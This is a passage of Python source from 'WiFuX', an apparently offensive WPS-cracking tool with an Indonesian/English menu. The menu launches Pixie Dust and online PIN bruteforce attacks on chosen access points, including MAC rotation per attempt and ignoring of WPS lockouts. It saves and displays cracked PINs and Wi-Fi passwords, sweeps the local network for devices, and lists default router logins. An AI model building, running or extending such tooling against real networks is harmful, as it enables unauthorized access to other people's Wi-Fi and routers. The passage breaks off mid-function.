    ('Required arguments:', 'Argumen wajib:'), ('Optional arguments:', 'Argumen opsional:'),
    ('Advanced arguments:', 'Argumen lanjutan:'),
    ('Name of the interface to use', 'Nama interface yang dipakai'),
    ('BSSID of the target AP', 'BSSID AP target'),
    ('Use the specified pin (arbitrary string or 4/8 digit pin)', 'Pakai PIN tertentu (string bebas atau PIN 4/8 digit)'),
    ('Run Pixie Dust attack', 'Jalankan serangan Pixie Dust'),
    ('Run online bruteforce attack', 'Jalankan serangan bruteforce online'),
    ('Run WPS push button connection', 'Jalankan koneksi tombol WPS'),
    ('Set the delay between pin attempts', 'Atur jeda antar percobaan PIN'),
    ('WPS response timeout in seconds', 'Timeout respons WPS dalam detik'),
    ('Wait time after AP locks WPS', 'Waktu tunggu setelah AP mengunci WPS'),
    ('Max PIN attempts before stopping', 'Maks percobaan PIN sebelum berhenti'),
    ('Ignore AP WPS lock announcements', 'Abaikan pengumuman kunci WPS AP'),
    ('Change MAC address on each bruteforce attempt', 'Ganti alamat MAC tiap percobaan bruteforce'),
    ('Run Pixiewps with --force option (bruteforce full range)', 'Jalankan Pixiewps dengan --force (bruteforce rentang penuh)'),
    ('Always print Pixiewps command', 'Selalu tampilkan perintah Pixiewps'),
    ('Use custom file with vulnerable devices list', 'Pakai file daftar perangkat rentan sendiri'),
    ('Down network interface when the work is finished', 'Matikan interface jaringan setelah selesai'),
    ('Run in a loop', 'Jalankan berulang (loop)'),
    ('Reverse order of networks in the list of networks', 'Balik urutan jaringan di daftar'),
    ('Activate MediaTek Wi-Fi interface driver on startup', 'Aktifkan driver interface Wi-Fi MediaTek saat mulai'),
    ('Verbose output', 'Output detail (verbose)'),
    ('Generate HTML report in reports/ after successful crack', 'Buat laporan HTML di reports/ setelah berhasil'),
    ('Automatically unblock WiFi rfkill on startup', 'Buka blokir rfkill WiFi otomatis saat mulai'),
    ('Sleep N seconds after 10 consecutive failures', 'Tidur N detik setelah 10 kegagalan berturut-turut'),
    ('Sleep Y seconds every X attempts (e.g. 10:5)', 'Tidur Y detik tiap X percobaan (mis. 10:5)'),
    ('Disable colored terminal output', 'Matikan output terminal berwarna'),
    ('Do not modify Android WiFi settings (Termux safe)', 'Jangan ubah pengaturan WiFi Android (aman Termux)'),
    ('M5/M7 response timeout in seconds', 'Timeout respons M5/M7 dalam detik'),
    ('Append cracked credentials to JSON file', 'Tambahkan kredensial terbuka ke file JSON'),
    ('Append cracked credentials to CSV file', 'Tambahkan kredensial terbuka ke file CSV'),
    ('Log all activity to file', 'Catat semua aktivitas ke file'),
    ('List all saved bruteforce sessions', 'Tampilkan semua sesi bruteforce tersimpan'),
    ('Resume bruteforce for specific BSSID', 'Lanjutkan bruteforce untuk BSSID tertentu'),
    ('Auto-add cracked APs to vuln list (vulnwsc.txt)', 'Tambah AP terbuka otomatis ke daftar rentan (vulnwsc.txt)'),
    ('Note: Credentials are saved automatically on success (no flag needed).', 'Catatan: Kredensial tersimpan otomatis saat berhasil (tanpa flag).'),
    ('ARGUMENT ERROR', 'ERROR ARGUMEN'), ('Interface name is required!', 'Nama interface wajib diisi!'),
    ('Find your interface:', 'Cari interface kamu:'), ('Need help?', 'Butuh bantuan?'),
    ('Full guide', 'Panduan lengkap'), ('All arguments', 'Semua argumen'),
    ('Pixie Dust attack', 'Serangan Pixie Dust'), ('Bruteforce attack', 'Serangan Bruteforce'),
    ('models)', 'model)'), ('Total:', 'Total:'),
]
def _localize(text):
    if LANG != 'id' or not isinstance(text, str):
        return text
    for en, idn in _PHRASES:
        if en in text:
            text = text.replace(en, idn)
    return text

import builtins as _builtins
_orig_print = _builtins.print
_orig_input = _builtins.input
def print(*args, **kwargs):
    _orig_print(*[_localize(a) if isinstance(a, str) else a for a in args], **kwargs)
def input(prompt=''):
    return _orig_input(_localize(prompt))



def _print_banner():
    print(green + '\n██╗    ██╗██╗███████╗██╗   ██╗██╗  ██╗\n██║    ██║██║██╔════╝██║   ██║╚██╗██╔╝\n██║ █╗ ██║██║█████╗  ██║   ██║ ╚███╔╝ \n██║███╗██║██║██╔══╝  ██║   ██║ ██╔██╗ \n╚███╔███╔╝██║██║     ╚██████╔╝██╔╝ ██╗\n ╚══╝╚══╝ ╚═╝╚═╝      ╚═════╝ ╚═╝  ╚═╝\x1b[0m\n\n\x1b[1;36m╭──────────────────────────────────────────╮\n\x1b[1;36m│ \x1b[1;33m✦ \x1b[1;32m' + tr('Penulis ', 'Author  ') + '\x1b[1;37m: GsmXteaM (CrackMe)           \x1b[1;36m│\n\x1b[1;36m│ \x1b[1;33m✦ \x1b[1;32mGitHub  \x1b[1;37m: GsmXteaM77                   \x1b[1;36m│\n\x1b[1;36m│ \x1b[1;33m✦ \x1b[1;32mFacebook\x1b[1;37m: Ojo.Dumeh.Gan                \x1b[1;36m│\n\x1b[1;36m│ \x1b[1;33m✦ \x1b[1;32mWebsite \x1b[1;37m: https://github.com/GsmXteaM77\x1b[1;36m│\n\x1b[1;36m╰──────────────────────────────────────────╯\x1b[0m\n       \x1b[1;35m★ \x1b[1;32m' + tr('Versi   ', 'Version ') + '\x1b[1;37m: \x1b[1;32mv3.5 \x1b[1;31m(' + tr('Rilis Terbaru', 'Latest Release') + ')\x1b[0m\n\n\x1b[1;37m[\x1b[1;31m!\x1b[1;37m] \x1b[1;33m' + tr('Update: Ketik ', 'Update: Type ') + '\x1b[1;32mwifux update\x1b[1;33m' + tr(' di terminal', ' in terminal') + '\x1b[0m\n\x1b[1;37m[\x1b[1;34m✦\x1b[1;37m] \x1b[1;33m' + tr('Kontak: ', 'Contact: ') + '\x1b[1;32mwifux contact \x1b[1;37m|\x1b[1;33m' + tr(' Bantuan: ', ' Help: ') + '\x1b[1;32mwifux help\x1b[0m\n')


class WiFuXMenu:
    '''
    Interactive menu — shown when wifux.py is run without arguments.
    All WiFuX features accessible from a single numbered menu.
    Contact option runs contact.py from the same directory.
    '''

    @property
    def MENU_ITEMS(self):
        return [('1', tr('Scan Otomatis Pintar', 'Smart Auto Scan')), ('2', tr('Scan & Pixie Dust', 'Scan & Pixie Dust')), ('3', tr('Scan & Bruteforce', 'Scan & Bruteforce')), ('4', tr('Target BSSID Tertentu', 'Target Specific BSSID')), ('5', tr('Daftar Sesi Tersimpan', 'List Saved Sessions')), ('6', tr('Analisis Sinyal', 'Signal Analysis')), ('7', tr('Daftar Rentan Pixie Dust', 'Pixie Dust Vuln List')), ('8', tr('Database Router', 'Router Database')), ('9', tr('Lihat Jaringan Terbuka', 'View Cracked Networks')), ('H', tr('Riwayat & Laporan', 'History & Reports')), ('P', tr('Profil Target', 'Target Profiles')), ('A', tr('Audit Pasif (Scan Saja)', 'Passive Audit (Scan Only)')), ('M', tr('Perangkat Aktif di Router', 'Active Devices on Router')), ('R', tr('Halaman Router', 'Router Page')), ('S', tr('Status Lisensi', 'License Status')), ('T', tr('Tema Premium', 'Premium Theme')), ('L', tr('Pilih Bahasa', 'Language')), ('0', tr('Kontak GSMXTEAM', 'Contact GSMXTEAM')), ('q', tr('Keluar', 'Exit'))]
    def __init__(self, interface='wlan0'):
        self.interface = interface

    def _clear(self):
        os.system('clear')

    def _header(self):
        _print_banner()
        _info = _saved_license_info() or {}
        _owner = _info.get('owner') or ''
        print(f'{yellow}★ Status: Premium' + (f' — {_owner}' if _owner else '') + f'{reset}')
        print(f'{cyan}{'━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━'}{reset}\n')

    def _show_menu(self):
        print(f'{cyan}┌─[ WiFuX ]─•─[ ' + tr('Menu Utama', 'Main Menu') + ' ]────────────────────┐' + reset)
        for item in self.MENU_ITEMS:
            key, label = item
            if key == 'q':
                print(f'{cyan}├{'──────────────────────────────────────────────'}┤{reset}')
                print(f'{cyan}│{reset}  {red}[{key}]{reset}  {red}{label}{reset}')
            else:
                num_clr = green if key not in ('0',) else yellow
                print(f'{cyan}│{reset}  {num_clr}[{key}]{reset}  {white}{label}{reset}')
        print(f'{cyan}└{'──────────────────────────────────────────────'}┘{reset}')
        notice = getattr(self, '_update_notice', None)
        if notice:
            print(f'{warn} {yellow}{notice}{reset}')
        print()

    def _check_root(self):
        if os.getuid() != 0:
            print(f"{err} " + tr('Opsi ini butuh root. Jalankan: sudo python wifux.py', 'This option requires root. Run: sudo python wifux.py'))
            input(f'[{yellow}?{reset}] ' + tr('Tekan Enter untuk lanjut...', 'Press Enter to continue...'))
            return False
        return True

    def _build_cmd(self, extra_args=''):
        script = os.path.abspath(sys.argv[0])
        return f'WIFUX_LANG={LANG} python {script} -i {self.interface} {extra_args}'.strip()

    def _run_cmd(self, cmd):
        self._clear()
        try:
            os.system(cmd)
        except (KeyboardInterrupt, EOFError):
            pass
        print()
        input(f'[{yellow}?{reset}] ' + tr('Tekan Enter untuk kembali ke menu...', 'Press Enter to return to menu...'))

    def _pause(self, msg=None):
        if msg is None:
            msg = tr('Tekan Enter untuk lanjut...', 'Press Enter to continue...')
        try:
            input(f'[{yellow}?{reset}] {msg}')
        except (KeyboardInterrupt, EOFError):
            pass

    def _opt_pixie(self):
        '''1 — Scan & Pixie Dust'''

        if not self._check_root():
            return
        self._run_cmd(self._build_cmd('-K'))

    def _opt_bruteforce(self):
        '''2 — Scan & Bruteforce'''

        if not self._check_root():
            return
        print(f"\n{info} " + tr('Pengaturan opsional (Enter untuk lewati):', 'Optional settings (press Enter to skip each):'))
        try:
            delay = input(f'  [{yellow}?{reset}] ' + tr('Jeda antar percobaan (detik) [0]: ', 'Delay between attempts (sec) [0]: ')).strip()
            max_att = input(f'  [{yellow}?{reset}] ' + tr('Maks percobaan [0=tanpa batas]: ', 'Max attempts [0=unlimited]: ')).strip()
            mac_ch = input(f'  [{yellow}?{reset}] ' + tr('Ganti MAC tiap percobaan? [y/N]: ', 'Change MAC each attempt? [y/N]: ')).strip().lower()
        except (KeyboardInterrupt, EOFError):
            pass
        else:
            extra = '-B'
            if delay and delay != '0':
                extra += f' -d {delay}'
            if max_att and max_att != '0':
                extra += f' -g {max_att}'
            if mac_ch == 'y':
                extra += ' -M'
            self._run_cmd(self._build_cmd(extra))

    def _opt_auto(self):
        '''3 — One-Pass Area Scanner'''

        if not self._check_root():
            return
        print(f"\n{info} " + tr('Pengaturan opsional (Enter untuk bawaan):', 'Optional settings (press Enter for defaults):'))
        try:
            p_timeout = input(f'  [{yellow}?{reset}] ' + tr('Timeout Pixie Dust per jaringan [30s]: ', 'Pixie Dust timeout per network [30s]: ')).strip()
            pin_timeout = input(f'  [{yellow}?{reset}] ' + tr('Timeout percobaan PIN [15s]: ', 'PIN attempt timeout [15s]: ')).strip()
            sig_thr = input(f'  [{yellow}?{reset}] ' + tr('Ambang sinyal minimum dBm [-85]: ', 'Min signal threshold dBm [-85]: ')).strip()
            reset_h = input(f'  [{yellow}?{reset}] ' + tr('Hapus riwayat serangan sebelumnya? [y/N]: ', 'Clear previous attack history? [y/N]: ')).strip().lower()
        except (KeyboardInterrupt, EOFError):
            pass
        else:
            extra = '--auto'
            if p_timeout:
                extra += f' --auto-timeout {p_timeout}'
            if pin_timeout:
                extra += f' --auto-pin-timeout {pin_timeout}'
            if sig_thr:
                extra += f' --auto-signal {sig_thr}'
            if reset_h == 'y':
                extra += ' --auto-reset'
            self._run_cmd(self._build_cmd(extra))

    def _opt_target(self):
        '''4 — Target Specific BSSID'''

        if not self._check_root():
            return
        try:
            bssid = input(f'\n  [{yellow}?{reset}] ' + tr('Masukkan BSSID target (AA:BB:CC:DD:EE:FF): ', 'Enter target BSSID (AA:BB:CC:DD:EE:FF): ')).strip().upper()
        except (KeyboardInterrupt, EOFError):
            return
        if not _re.fullmatch(r'([0-9A-F]{2}:){5}[0-9A-F]{2}', bssid):
            print(f"{err} " + tr('Format BSSID tidak valid.', 'Invalid BSSID format.'))
            self._pause()
            return
        print(f"\n{info} " + tr('Pilih mode serangan:', 'Choose attack mode:'))
        print(f'  {green}[1]{reset}  Pixie Dust')
        print(f'  {green}[2]{reset}  Pixie Dust + Force')
        print(f'  {green}[3]{reset}  Bruteforce')
        print(f'  {green}[4]{reset}  Bruteforce + MAC Changer')
        print(f"  {green}[5]{reset}  " + tr('Coba PIN tertentu', 'Try specific PIN'))
        print(f"  {green}[6]{reset}  " + tr('Cek laporan kerentanan', 'Check vulnerability report'))
        print()
        try:
            mode = input(f'  [{yellow}?{reset}] ' + tr('Pilih [1-6]: ', 'Select [1-6]: ')).strip()
        except (KeyboardInterrupt, EOFError):
            return
        if mode == '1':
            extra = f'-b {bssid} -K'
        elif mode == '2':
            extra = f'-b {bssid} -K -F'
        elif mode == '3':
            extra = f'-b {bssid} -B'
        elif mode == '4':
            extra = f'-b {bssid} -B -M'
        elif mode == '5':
            try:
                pin = input(f'  [{yellow}?{reset}] ' + tr('Masukkan PIN: ', 'Enter PIN: ')).strip()
            except (KeyboardInterrupt, EOFError):
                return
            if not pin.isdigit() or len(pin) not in (4, 8):
                print(f"{err} " + tr('PIN harus 4 atau 8 digit angka.', 'PIN must be 4 or 8 digits.'))
                self._pause()
                return
            extra = f'-b {bssid} -p {pin}'
        elif mode == '6':
            extra = f'-b {bssid} -K --check-vuln'
        else:
            print(f"{err} " + tr('Opsi tidak valid.', 'Invalid option.'))
            self._pause()
            return
        self._run_cmd(self._build_cmd(extra))

    def _opt_sessions(self):
        '''5 — List Saved Sessions'''

        self._run_cmd(self._build_cmd('--list-sessions'))

    def _opt_signal(self):
        '''6 — Signal Analysis'''

        if not self._check_root():
            return
        self._run_cmd(self._build_cmd('--signal-analysis -K'))

    def _opt_pixie_list(self):
        '''7 — Pixie Dust Vuln List'''

        self._run_cmd(self._build_cmd('--pixie-list'))

    def _opt_db(self):
        '''8 — Router Database'''

        self._run_cmd(self._build_cmd('--list-all-models'))

    def _opt_cracked(self):
        '''9 — View Cracked Networks'''

        sessions_dir = str(pathlib.Path.home()) + '/.WiFuX/sessions/'
        storage = StorageManager(sessions_dir)
        self._clear()
        self._header()
        networks = storage.cracked_networks
        if not networks:
            print(f'{cyan}┌─[ WiFuX ]─•─[ ' + tr('Jaringan Terbuka', 'Cracked Networks') + ' ]───────────────────┐' + reset)
            print(f'{cyan}│{reset}')
            print(f'{cyan}│{reset}  {warn} ' + tr('Belum ada jaringan yang terbuka.', 'No cracked networks found yet.'))
            print(f'{cyan}│{reset}  {info} ' + tr('Pakai opsi 1-4 untuk membuka jaringan dulu.', 'Use options 1-4 to crack networks first.'))
            print(f'{cyan}│{reset}')
            print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}')
        else:
            total = len(networks)
            print(f'{cyan}┌─[ WiFuX ]─•─[ ' + tr('Jaringan Terbuka', 'Cracked Networks') + f' ]─[ Total: {total} ]' + '────────' + '┐' + reset)
            print(f'{cyan}│{reset}')
            for i, (bssid, data) in enumerate(networks.items(), 1):
                essid = data.get('essid', 'N/A')
                pin = data.get('pin', 'N/A')
                psk = data.get('psk', data.get('password', 'N/A'))
                date = data.get('date', data.get('timestamp', 'N/A'))
                if isinstance(date, str) and 'T' in date:
                    date = date[:16].replace('T', ' ')
                print(f'{cyan}│{reset}  {yellow}#{i}{reset}')
                print(f'{cyan}│{reset}    BSSID : {cyan}{bssid}{reset}')
                print(f'{cyan}│{reset}    ESSID : {white}{essid}{reset}')
                print(f'{cyan}│{reset}    PIN   : {green}{pin}{reset}')
                print(f'{cyan}│{reset}    PSK   : {green}{psk}{reset}')
                print(f"{cyan}│{reset}    " + tr('Tanggal', 'Date') + f'  : {light_gray}{date}{reset}')
                if not i < total:
                    continue
                print(f'{cyan}│{reset}  {'────────────────────────────────────────────'}')
                continue
            print(f'{cyan}│{reset}')
            print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}')
        print()
        self._pause()


    def _opt_history(self):
        '''H — Riwayat & Laporan / History & Reports'''
        sessions_dir = str(pathlib.Path.home()) + '/.WiFuX/sessions/'
        storage = StorageManager(sessions_dir)
        networks = list(storage.cracked_networks.values())
        print(f'{cyan}┌─[ WiFuX ]─•─[ ' + tr('Riwayat & Laporan', 'History & Reports') + f' ]─[ Total: {len(networks)} ]┐{reset}')
        if not networks:
            print(f'{cyan}│{reset}  {warn} ' + tr('Belum ada jaringan yang terbuka.', 'No cracked networks found yet.'))
        for i, data in enumerate(networks, 1):
            date = str(data.get('date', data.get('timestamp', 'N/A')))[:16].replace('T', ' ')
            print(f"{cyan}│{reset}  {yellow}#{i}{reset} {white}{data.get('essid', 'N/A')}{reset} | {cyan}{data.get('bssid', 'N/A')}{reset}")
            print(f"{cyan}│{reset}    PIN: {green}{data.get('pin', 'N/A')}{reset} | PSK: {green}{data.get('psk', data.get('password', 'N/A'))}{reset} | {light_gray}{date}{reset}")
        print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}')
        if not networks:
            self._pause(); return
        print(f"  {green}[1]{reset}  " + tr('Ekspor laporan HTML', 'Export HTML report'))
        print(f"  {green}[2]{reset}  " + tr('Ekspor laporan TXT', 'Export TXT report'))
        print(f"  {green}[3]{reset}  " + tr('Ekspor laporan JSON', 'Export JSON report'))
        print(f"  {red}[0]{reset}  " + tr('Kembali', 'Back'))
        try:
            choice = input(f'[{yellow}?{reset}] ' + tr('Pilih ekspor: ', 'Select export: ')).strip()
        except (KeyboardInterrupt, EOFError):
            return
        if choice in ('1', '2', '3'):
            reports_dir = os.path.dirname(os.path.abspath(sys.argv[0])) + '/reports/'
            gen = AdvancedReportGenerator(reports_dir)
            path = {'1': gen.generate_html, '2': gen.generate_txt, '3': gen.generate_json_report}[choice](networks)
            if path:
                print(f'{ok} ' + tr('Laporan tersimpan: ', 'Report saved: ') + f'{green}{path}{reset}')
        self._pause()

    def _opt_profiles(self):
        '''P — Profil Target / Target Profiles'''
        while True:
            profiles = load_profiles()
            print(f'{cyan}┌─[ WiFuX ]─•─[ ' + tr('Profil Target', 'Target Profiles') + f' ]─[ Total: {len(profiles)} ]┐{reset}')
            if not profiles:
                print(f'{cyan}│{reset}  {info} ' + tr('Belum ada profil tersimpan.', 'No saved profiles yet.'))
            for i, prof in enumerate(profiles, 1):
                print(f"{cyan}│{reset}  {yellow}[{i}]{reset} {white}{prof.get('label', '')}{reset} | {cyan}{prof.get('bssid', '')}{reset} | {prof.get('mode', '')}")
            print(f'{cyan}└─[ Stay With GSMXTEAM ]──────────────────────────────────┘{reset}')
            print(f"  {green}[a]{reset}  " + tr('Tambah profil', 'Add profile'))
            print(f"  {green}[d]{reset}  " + tr('Hapus profil', 'Delete profile'))
            print(f"  {red}[0]{reset}  " + tr('Kembali', 'Back'))
            try:
                choice = input(f'[{yellow}?{reset}] ' + tr('Pilih profil untuk dijalankan, atau a/d/0: ', 'Select profile to run, or a/d/0: ')).strip().lower()
            except (KeyboardInterrupt, EOFError):
                return
            if choice in ('0', 'q', ''):
                return
            if choice == 'a':
                try:
                    label = input(f'  [{yellow}?{reset}] ' + tr('Label profil: ', 'Profile label: ')).strip()
                    bssid = input(f'  [{yellow}?{reset}] ' + tr('BSSID target (AA:BB:CC:DD:EE:FF): ', 'Target BSSID (AA:BB:CC:DD:EE:FF): ')).strip().upper()
                except (KeyboardInterrupt, EOFError):
                    continue
                if not _re.fullmatch(r'([0-9A-F]{2}:){5}[0-9A-F]{2}', bssid):
                    print(f"{err} " + tr('Format BSSID tidak valid.', 'Invalid BSSID format.')); continue
                print(f"  {green}[1]{reset} Pixie Dust  {green}[2]{reset} Bruteforce  {green}[3]{reset} PBC  {green}[4]{reset} " + tr('PIN tertentu', 'Specific PIN'))
                try:
                    mode_no = input(f'  [{yellow}?{reset}] ' + tr('Pilih mode [1-4]: ', 'Select mode [1-4]: ')).strip()
                    pin = ''
                    if mode_no == '4':
                        pin = input(f'  [{yellow}?{reset}] ' + tr('Masukkan PIN: ', 'Enter PIN: ')).strip()
                        if not pin.isdigit() or len(pin) not in (4, 8):
                            print(f"{err} " + tr('PIN harus 4 atau 8 digit angka.', 'PIN must be 4 or 8 digits.')); continue
                except (KeyboardInterrupt, EOFError):
                    continue
                modes = {'1': 'pixie', '2': 'bruteforce', '3': 'pbc', '4': 'pin'}
                if mode_no not in modes:
                    print(f"{err} " + tr('Opsi tidak valid.', 'Invalid option.')); continue
                add_profile(label, bssid, modes[mode_no], pin)
                print(f'{ok} ' + tr('Profil tersimpan.', 'Profile saved.'))
                continue
            if choice == 'd':
                try:
                    no = input(f'  [{yellow}?{reset}] ' + tr('Nomor profil yang dihapus: ', 'Profile number to delete: ')).strip()
                    removed = delete_profile(int(no) - 1)
                except (KeyboardInterrupt, EOFError, ValueError):
                    removed = None
                print(f'{ok} ' + tr('Profil dihapus.', 'Profile deleted.') if removed else f"{err} " + tr('Opsi tidak valid.', 'Invalid option.'))
                continue
            if choice.isdigit() and 1 <= int(choice) <= len(profiles):
                if not self._check_root():
                    return
                prof = profiles[int(choice) - 1]
                mode = prof.get('mode', 'pixie')
                if mode == 'pbc':
                    extra = f"--pbc -b {prof['bssid']}"
                elif mode == 'bruteforce':
                    extra = f"-b {prof['bssid']} -B"
                elif mode == 'pin':
                    extra = f"-b {prof['bssid']} -p {prof.get('pin', '')}"
                else:
                    extra = f"-b {prof['bssid']} -K"
                self._run_cmd(self._build_cmd(extra))
                return
            print(f"{err} " + tr('Opsi tidak valid.', 'Invalid option.'))

    def _opt_passive(self):
        '''A — Audit Pasif / Passive Audit (scan only, no attack)'''
        if not self._check_root():
            return
        self._run_cmd(self._build_cmd('--passive-audit'))

    def _opt_contact(self):
        '''0 — Contact GSMXTEAM via contact.py'''

        contact_path = os.path.join(os.path.dirname(os.path.abspath(sys.argv[0])), 'contact.py')
        if not os.path.exists(contact_path):
            print(f"\n{err} " + tr('contact.py tidak ditemukan di folder yang sama.', 'contact.py not found in same directory.'))
            print(f"{info} " + tr('Diharapkan: ', 'Expected: ') + f'{contact_path}')
            self._pause()
            return
        try:
            os.system(f'WIFUX_LANG={LANG} python {contact_path}')
        except (KeyboardInterrupt, EOFError):
            pass


    def _opt_language(self):
        '''L — Pilih Bahasa / Language'''
        while True:
            self._clear()
            self._header()
            print(f'{cyan}┌─[ WiFuX ]─•─[ ' + tr('Pilih Bahasa', 'Language') + ' ]────────────────────┐' + reset)
            print(f'{cyan}│{reset}  {green}[1]{reset}  {white}Bahasa Indonesia{reset}' + (f'  {green}✔{reset}' if LANG == 'id' else ''))
            print(f'{cyan}│{reset}  {green}[2]{reset}  {white}English{reset}' + (f'  {green}✔{reset}' if LANG == 'en' else ''))
            print(f'{cyan}├──────────────────────────────────────────────┤{reset}')
            print(f'{cyan}│{reset}  {red}[0]{reset}  {red}' + tr('Kembali', 'Back') + f'{reset}')
            print(f'{cyan}└──────────────────────────────────────────────┘{reset}')
            print()
            try:
                choice = input(f'[{yellow}?{reset}] ' + tr('Pilih bahasa: ', 'Select language: ')).strip().lower()
            except (KeyboardInterrupt, EOFError):
                return
            if choice in ('0', 'q', ''):
                return
            elif choice == '1':
                set_lang('id')
                print(f'\n{ok} Bahasa: Bahasa Indonesia')
                time.sleep(1)
                return
            elif choice == '2':
                set_lang('en')
                print(f'\n{ok} Language: English')
                time.sleep(1)
                return
            else:
                print(f"\n{err} " + tr('Opsi tidak valid.', 'Invalid option.'))
                time.sleep(1)





    def _opt_monitor(self):
        '''M — Peta Perangkat / Device Map (kode menu 11 Reverse_Wifi) '''
        import json as _json, datetime as _dt, ipaddress as _ipa
        while True:
            self._clear(); self._header()
            subnet = _subnet_info()
            print(f'{cyan}┌─[ WiFuX Premium ]─•─[ ' + tr('Perangkat Aktif di Router', 'Active Devices on Router') + f' ]────────┐{reset}')
            print(f"{cyan}│{reset}  Subnet  : {subnet['network']}")
            print(f"{cyan}│{reset}  Gateway : {subnet['gateway']}")
            print(f"{cyan}│{reset}  " + tr('IP lokal', 'Local IP') + f" : {subnet['local_ip']}")
            print(f'{cyan}│{reset}  {green}[1]{reset} ' + tr('Pindai perangkat aktif', 'Scan active devices'))
            print(f'{cyan}│{reset}  {green}[2]{reset} ' + tr('Tampilkan hasil terakhir', 'Show last result'))
            print(f'{cyan}│{reset}  {red}[0]{reset} ' + tr('Kembali', 'Back'))
            print(f'{cyan}└──────────────────────────────────────────────────┘{reset}')
            try:
                choice = input(f'[{yellow}?{reset}] ' + tr('Pilih tindakan: ', 'Choose action: ')).strip()
            except (KeyboardInterrupt, EOFError):
                return
            if choice in ('0', 'q'):
                return
            if choice == '2':
                try:
                    data = _json.loads((Path.home() / '.WiFuX' / 'lan_map.json').read_text(encoding='utf-8'))
                    for i, d in enumerate(data.get('devices', []), 1):
                        print(f"{green}[{i:02d}]{reset} {white}{d['ip']}{reset} — {d['role']}")
                        print(f"     MAC {yellow}{d['mac']}{reset} | {d['vendor']}")
                except Exception:
                    print(f'{warn} ' + tr('Belum ada peta. Pindai dulu dengan [1].', 'No map yet. Scan first with [1].'))
                self._pause(tr('Tekan Enter untuk kembali...', 'Press Enter to return...'))
                continue
            if choice != '1':
                print(f'{warn} ' + tr('Pilihan tidak valid.', 'Invalid choice.'))
                self._pause(tr('Tekan Enter untuk kembali...', 'Press Enter to return...'))
                continue
            net = subnet.get('network_obj')
            if net is None:
                print(f'{warn} ' + tr('Subnet tidak terdeteksi. Cek WiFi dulu.', 'Subnet not detected. Check WiFi first.'))
                self._pause(tr('Tekan Enter untuk kembali...', 'Press Enter to return...'))
                continue
            hosts = [str(h) for h in list(net.hosts())[:254]]
            live = _ping_sweep(hosts)
            arp = _read_arp_table()
            gateway, local = subnet['gateway'], subnet['local_ip']
            real = [ip for ip in live if ip in arp or ip in (gateway, local)]
            phantom = len(live) - len(real)
            for extra in (gateway, local):
                if _valid_ip(extra) and extra not in real:
                    real.append(extra)
            real = sorted(set(real), key=lambda ip: int(_ipa.ip_address(ip)))
            devices = []
            for ip in real:
                mac = arp.get(ip, '-')
                if ip == local and mac == '-':
                    mac = _local_mac()
                vendor, _src = _vendor_lookup(mac)
                role = tr('Gateway (router/AP)', 'Gateway (router/AP)') if ip == gateway else (tr('Perangkat ini', 'This device') if ip == local else tr('Perangkat lain', 'Other device'))
                devices.append({'ip': ip, 'mac': mac, 'vendor': vendor, 'role': role, 'ping_ok': ip in live})
            print(f"\n{cyan}┌─[ WiFuX Premium ]─•─[ " + tr('Perangkat Aktif di Router', 'Active Devices on Router') + f" ]─[ {len(devices)} " + tr('Aktif', 'Active') + f" ]┐{reset}")
            for i, d in enumerate(devices, 1):
                print(f"{cyan}│{reset}  {green}[{i:02d}]{reset} {white}{d['ip']}{reset} — {d['role']}")
                print(f"{cyan}│{reset}       MAC {yellow}{d['mac']}{reset} | {d['vendor']}")
                if not d['ping_ok']:
                    print(f"{cyan}│{reset}       " + tr('(tidak menjawab ping)', '(no ping reply)'))
            if phantom:
                print(f"{cyan}│{reset}  {phantom} " + tr('host hantu disaring (dijawab router).', 'phantom hosts filtered (answered by router).'))
            print(f'{cyan}└──────────────────────────────────────────────┘{reset}')
            try:
                _dir = Path.home() / '.WiFuX'; _dir.mkdir(parents=True, exist_ok=True)
                (_dir / 'lan_map.json').write_text(_json.dumps({'generated_at': _dt.datetime.now().astimezone().isoformat(timespec='seconds'), 'subnet': subnet['network'], 'gateway': gateway, 'devices': devices, 'phantom_count': phantom}, indent=2, ensure_ascii=False), encoding='utf-8')
                print(f'{ok} ' + tr('Peta tersimpan: ~/.WiFuX/lan_map.json', 'Map saved: ~/.WiFuX/lan_map.json'))
            except Exception:
                pass
            self._pause(tr('Tekan Enter untuk kembali...', 'Press Enter to return...'))

    def _opt_router(self):
        '''R — Halaman Router / Router Page (Premium)'''
        import subprocess as _sp
        gateway = ''
        # Deteksi gateway dari tabel routing
        try:
            out = _sp.run(['ip', 'route'], capture_output=True, text=True, timeout=5).stdout
            for line in out.splitlines():
                parts = line.split()
                if parts[:1] == ['default'] and 'via' in parts:
                    gateway = parts[parts.index('via') + 1]
                    break
        except Exception:
            pass
        if not gateway:
            try:
                out = _sp.run(['getprop', 'dhcp.wlan0.gateway'], capture_output=True, text=True, timeout=5).stdout.strip()
                gateway = out
            except Exception:
                pass
        if not gateway:
            gateway = '192.168.1.1'
        url = f'http://{gateway}'
        print(f'{cyan}┌─[ WiFuX Premium ]─•─[ ' + tr('Halaman Router', 'Router Page') + f' ]────────┐{reset}')
        _arp = _read_arp_table()
        _mac = _arp.get(gateway, '-')
        _vendor, _ = _vendor_lookup(_mac)
        print(f'{cyan}│{reset}  Gateway : {green}{gateway}{reset}')
        print(f'{cyan}│{reset}  MAC     : {yellow}{_mac}{reset}')
        print(f'{cyan}│{reset}  ' + tr('Model   : ', 'Model   : ') + f'{white}{_vendor}{reset}')
        print(f'{cyan}│{reset}  URL     : {white}{url}{reset}')
        _creds = DEFAULT_ROUTER_CREDS.get(_vendor.split()[0], []) if _vendor not in ('-', tr('Tidak dikenal', 'Unknown')) else []
        if _creds:
            print(f'{cyan}│{reset}  ' + tr('User/Pass default:', 'Default user/pass:'))
            print(f'{cyan}│{reset}  {white}{"User":<16}{"Password"}{reset}')
            for _u, _pw in _creds:
                print(f'{cyan}│{reset}  {green}{_u:<16}{reset}{yellow}{_pw or tr("(kosong)", "(empty)")}{reset}')
        print(f'{cyan}└──────────────────────────────────────────────┘{reset}')
        print()
        try:
            choice = input(f'[{yellow}?{reset}] ' + tr('Buka halaman router sekarang? [Y/n]: ', 'Open router page now? [Y/n]: ')).strip().lower()
        except (KeyboardInterrupt, EOFError):
            return
        if choice in ('n', 'no'):
            return
        cmds = []
        try:
            if os.getuid() == 0:
                cmds.append(['su', '-c', f'am start --user 0 -a android.intent.action.VIEW -d "{url}"'])
        except Exception:
            pass
        cmds += [['termux-open-url', url], ['xdg-open', url]]
        for cmd in cmds:
            try:
